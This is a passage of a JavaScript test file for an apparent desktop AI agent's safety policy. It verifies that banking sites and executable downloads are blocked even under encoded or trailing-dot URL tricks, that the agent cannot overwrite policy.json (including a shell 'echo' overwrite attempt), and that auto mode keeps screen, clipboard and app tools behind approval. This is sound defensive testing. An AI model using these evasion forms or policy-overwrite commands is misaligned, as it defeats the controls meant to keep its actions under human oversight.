      const events = sseEvents((await answered).text);
      expect(events.filter((e) => e.event === 'token').map((e) => e.data.t).join('')).toBe('Okay, I did not look at your screen.');
      expect(shots.length).toBe(before.shots);
      expect(stub.requests.filter((r) => r.path === '/api/chat').length).toBe(before.chats);
    });
    it('a long message about something else is an ordinary chat message (no card, no picture)', async () => {
      const chatId = await newChat();
      const res = await as(request(app).post('/api/chat')).send({ chatId, message: 'what is on screen in this React component when it renders?' });
      expect(sseEvents(res.text).some((e) => e.event === 'approval')).toBe(false);
    });
  });
});

// The multi-agent security review of P5.6 found these; each one is pinned here.
describe('review fixes (P5.6)', () => {
  const policy = parsePolicy(JSON.parse(fs.readFileSync(new URL('../policy.json', import.meta.url), 'utf8')));
  const registry = createRegistry(createHostTools(createHost({ apps: { Notepad: process.execPath }, run: async () => ({}), platform: () => true })), { exposeFor: () => ['*'] });
  const d = (name, args, mode = 'act') => decide(policy, { name, args }, { workspace: process.cwd(), mode, startedAt: Date.now() }, { pathArgsOf: (n) => (n === 'write_file' || n === 'apply_patch' ? ['path'] : registry.pathArgsOf(n)), alwaysAsk: registry.alwaysAsk });

  it('a banking host with a trailing dot is the same site', () => {
    for (const u of ['https://paypal.com./', 'https://www.chase.com./login', 'https://PAYPAL.com%2e/', 'https://secure.chase.com.:443/']) expect(blockedReason(u), u).toMatch(/banking or payment/);
    expect(blockedReason('https://notpaypal.com./')).toBeNull();
  });
  it('downloads are found with a trailing slash, ;params, encoding, a query value and the newer script types', () => {
    for (const u of ['https://x.com/a.exe/', 'https://x.com/a.exe;v=1', 'https://x.com/a%2eexe', 'https://x.com/dl?file=setup.exe', 'https://x.com/Setup.hta', 'https://x.com/a.lnk', 'https://x.com/a.docm']) expect(blockedReason(u), u).toMatch(/downloads/);
  });
  it('ordinary pages named like files are not hard-denied (Node.js, Amazon.com)', () => {
    expect(blockedReason('https://en.wikipedia.org/wiki/Node.js')).toBeNull();
    expect(blockedReason('https://en.wikipedia.org/wiki/Amazon.com')).toBeNull();
  });
  it('both the url and the target argument are checked by deny-blocked-sites', () => {
    expect(d('open_path', { url: 'https://example.com', target: 'https://paypal.com' }).decision).toBe('deny');
  });
  it('the agent can never write or edit policy.json, in any mode', () => {
    for (const mode of ['act', 'auto']) {
      expect(d('write_file', { path: 'policy.json', content: '{}' }, mode).decision, mode).toBe('deny');
      expect(d('apply_patch', { path: 'backend/policy.json', patch: 'x' }, mode).decision, mode).toBe('deny');
    }
    expect(d('run_shell', { command: 'echo {} > backend/policy.json' }).decision).toBe('deny');
  });
  it('auto mode cannot turn open_path or open_app into allows, even with "*" in the list', () => {
    const base = JSON.parse(fs.readFileSync(new URL('../policy.json', import.meta.url), 'utf8'));
    const wide = parsePolicy({ ...base, modes: { ...base.modes, auto: { exposeTools: ['*'], askBecomesAllowFor: ['*'], maxMinutes: 30 } } });
    for (const [name, args] of [['open_path', { target: 'C:\\x\\a.txt' }], ['open_app', { name: 'Notepad' }], ['clipboard_write', { text: 'a' }], ['screenshot', {}]]) {
      expect(decide(wide, { name, args }, { workspace: process.cwd(), mode: 'auto', startedAt: Date.now() }, { pathArgsOf: registry.pathArgsOf, alwaysAsk: registry.alwaysAsk }).decision, name).toBe('ask');
    }
  });
  it('a file or folder whose name starts with two dots is inside the allowed folder', () => {
    const root = tmp('p56-dots-');
    fs.mkdirSync(path.join(root, '..hid'));
    fs.writeFileSync(path.join(root, '..hid', 'c.txt'), 'x');
    const host = createHost({ openFolders: [root], run: async () => ({}), platform: () => true });
    expect(host.checkTarget(path.join(root, '..hid', 'c.txt')).kind).toBe('path');
  });
  it('clipboard text with a NUL is refused before the card, and the card shows all of the text', async () => {
    const tool = registry.get('clipboard_write');
    expect(await tool.precheck({ text: 'a\0b' })).toMatchObject({ error: { code: 'BAD_TEXT' } });
    const long = `${'x'.repeat(900)}-THE-END`;
    expect(await tool.preview({ text: long })).toContain('THE-END');
  });
  it('the child PowerShell gets no backend secrets in its environment', async () => {
    const seen = [];
    const host = createHost({ platform: () => true, run: undefined });
    expect(host).toBeTruthy();
    const code = fs.readFileSync(new URL('../src/sandbox/host.js', import.meta.url), 'utf8');
    expect(code).toContain('...childEnv()');
    expect(code).not.toMatch(/\.\.\.process\.env/);
    seen.push(code);
  });
  it('the shortcut run is not read into memory later, and neither is a reply that describes the screen', () => {
    const memory = fs.readFileSync(new URL('../src/memory/service.js', import.meta.url), 'utf8');
    expect(memory).toContain("Look at the screen:%");
    expect(memory).toMatch(/meta NOT LIKE/);
  });
});
